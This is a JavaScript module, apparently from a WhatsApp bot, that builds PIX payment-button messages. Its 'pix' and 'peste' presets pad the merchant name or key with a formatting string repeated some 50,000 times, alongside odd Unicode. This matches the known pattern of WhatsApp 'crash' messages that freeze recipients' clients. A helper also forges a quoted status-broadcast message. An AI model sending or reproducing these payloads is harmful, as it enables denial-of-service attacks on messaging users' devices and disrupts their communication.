// src/lib/pix.js
// Payloads de "pix" compartilhados pelos comandos pix/peste/fix/quoted.
// Antes eram quatro arquivos quase idênticos com o mesmo payload copiado.

import { getConfig } from "../core/config.js";

const buildPaymentPayload = ({
  merchantName,
  key,
  keyType = "PHONE",
  flowType = "APPSWITCH",
  referenceId = "4WEJFK1EUD6",
  itemName = "",
  quantity = 0,
  sharePaymentStatus = false,
  softDeleted = false,
  referral = "chat_attachment"
}) => ({
  currency: "BRL",
  total_amount: { value: 0, offset: 100 },
  reference_id: referenceId,
  type: "physical-goods",
  order: {
    status: "pending",
    subtotal: { value: 0, offset: 100 },
    order_type: "ORDER",
    items: [
      {
        name: itemName,
        amount: { value: 0, offset: 100 },
        quantity,
        sale_amount: { value: 0, offset: 100 }
      }
    ]
  },
  payment_settings: [
    {
      type: "pix_static_code",
      pix_static_code: {
        merchant_name: merchantName,
        key,
        key_type: keyType,
        flow_type: flowType
      }
    }
  ],
  share_payment_status: sharePaymentStatus,
  is_soft_deleted: softDeleted,
  referral
});

const spam = (times) => Array(times).fill("~*_61·12·1111_*~").join("");

/** Chave PIX vem de `pix.chave` na configuração — não fica no código. */
const chavePix = () => String(getConfig().pix?.chave ?? "");

export const PRESETS = {
  pix: () => ({
    merchantName: `ݴԌᴜṣṬ Ⅹ${spam(52000)}`,
    key: chavePix(),
    keyType: "PHONE",
    itemName: "by gusxtyz",
    sharePaymentStatus: true,
    softDeleted: true
  }),
  peste: () => ({
    merchantName: "gusx",
    key: `ݴԌᴜṣṬ Ⅹ${spam(50000)}`,
    keyType: "PHONE",
    itemName: "by gusxtyz"
  }),
  fix: () => ({
    merchantName: "Gozadinhoxxxxx",
    key: "+5544666666666",
    keyType: "PHONE"
  })
};

export const sendPixButton = async (sock, jid, preset = {}) => {
  const payload = buildPaymentPayload(preset);

  return sock.relayMessage(
    jid,
    {
      interactiveMessage: {
        nativeFlowMessage: {
          buttons: [{ name: "payment_info", buttonParamsJson: JSON.stringify(payload) }]
        }
      }
    },
    {}
  );
};

export const sendQuotedPix = async (sock, jid, preset = {}) => {
  const payload = buildPaymentPayload({
    merchantName: "by gusxtyz",
    key: "by gusxtyz",
    keyType: "CPF",
    flowType: "DEFAULT",
    referenceId: "FREELANCE01",
    itemName: "gusx",
    quantity: 1,
    sharePaymentStatus: true,
    ...preset
  });

  return sock.sendMessage(jid, {
    text: "quoted",
    contextInfo: {
      stanzaId: `gusx${Date.now()}`,
      participant: "0@s.whatsapp.net",
      remoteJid: "status@broadcast",
      quotedMessage: {
        interactiveMessage: {
          nativeFlowMessage: {
            buttons: [{ name: "payment_info", buttonParamsJson: JSON.stringify(payload) }]
          }
        }
      }
    }
  });
};

export const pinMessage = async (sock, jid, key, seconds = 2592000) =>
  sock.sendMessage(jid, { pin: key, time: seconds, type: 1 });

export default { PRESETS, sendPixButton, sendQuotedPix, pinMessage };
